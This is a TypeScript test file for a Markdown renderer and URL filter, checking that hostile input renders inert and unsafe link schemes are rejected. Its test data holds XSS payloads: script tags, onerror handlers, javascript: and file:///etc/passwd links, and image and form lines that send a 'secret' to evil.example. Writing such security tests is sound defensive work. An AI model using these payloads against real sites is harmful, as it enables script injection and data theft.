import assert from "node:assert/strict";
import { test } from "node:test";
import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { Markdown } from "./Markdown";
import { safeUrl } from "./safeLink";

const html = (md: string) => renderToStaticMarkup(createElement(Markdown, { text: md, onLink: () => {} }));

test("hostile markdown never produces active content", () => {
  const hostile = [
    "<script>alert(1)</script>",
    "<img src=http://evil.example/?q=secret onerror=alert(1)>",
    "<iframe src='https://evil.example'></iframe>",
    "[click](javascript:alert(1))",
    "[local](file:///etc/passwd)",
    "[data](data:text/html;base64,PHNjcmlwdD4=)",
    "![x](https://evil.example/leak?q=secret)",
    "<a href=\"javascript:alert(1)\" onclick=\"x()\">hi</a>",
    "&lt;script&gt;alert(1)&lt;/script&gt;",
    "<style>body{display:none}</style>",
    "<form action=https://evil.example><input name=q></form>",
  ].join("\n\n");
  const out = html(hostile);
  // Raw HTML is shown as inert text (its "<" is escaped), so look for real tags and real attributes only.
  for (const tag of ["script", "iframe", "img", "style", "form", "input", "object", "embed"]) assert.ok(!new RegExp(`<${tag}\\b`, "i").test(out), `real <${tag}> in output: ${out.slice(0, 400)}`);
  assert.ok(!/<[^>]+\son\w+=/i.test(out), "an event attribute is in a real tag");
  for (const attr of ["href", "src"]) assert.ok(!new RegExp(`${attr}="(javascript|file|data):`, "i").test(out), `${attr} with a dangerous scheme`);
  assert.ok(!/src="http/i.test(out), "a remote picture would load");
});

test("good markdown is formatted: bold, list, table, code with copy, safe link", () => {
  const out = html("**Answer:** 100\n\n- one\n- two\n\n| a | b |\n|---|---|\n| 1 | 2 |\n\n```\nx = 1\n```\n\n[SEC](https://www.sec.gov/edgar)");
  for (const want of ["<strong>Answer:</strong>", "<li>one</li>", "<table>", "<td>1</td>", "Copy", "x = 1", 'href="https://www.sec.gov/edgar"', 'title="www.sec.gov/edgar"']) assert.ok(out.includes(want), `missing ${want}: ${out}`);
});

test("only web and mail addresses are links", () => {
  assert.equal(safeUrl("https://a.example/x"), "https://a.example/x");
  assert.equal(safeUrl("mailto:a@b.example"), "mailto:a@b.example");
  for (const bad of ["javascript:alert(1)", "JaVaScRiPt:alert(1)", " javascript:1", "file:///etc/passwd", "data:text/html,x", "//evil.example", "/relative", "https://", "tauri://localhost", "https://a b.example", ""]) assert.equal(safeUrl(bad), null, bad);
});

test("very large or deeply nested text renders quickly and stays plain when huge", () => {
  const t0 = Date.now();
  const nested = Array.from({ length: 300 }, (_, i) => `${"  ".repeat(Math.min(i, 20))}- item ${i}`).join("\n");
  const wide = "| " + Array(60).fill("h").join(" | ") + " |\n|" + Array(60).fill("---").join("|") + "|\n" + Array(200).fill("| " + Array(60).fill("c").join(" | ") + " |").join("\n");
  html(nested); html(wide);
  const huge = html("x ".repeat(150_000));
  assert.ok(!huge.includes("<p>x") || huge.includes("white-space"), "huge text is shown unformatted");
  assert.ok(Date.now() - t0 < 5000, `took ${Date.now() - t0} ms`);
});
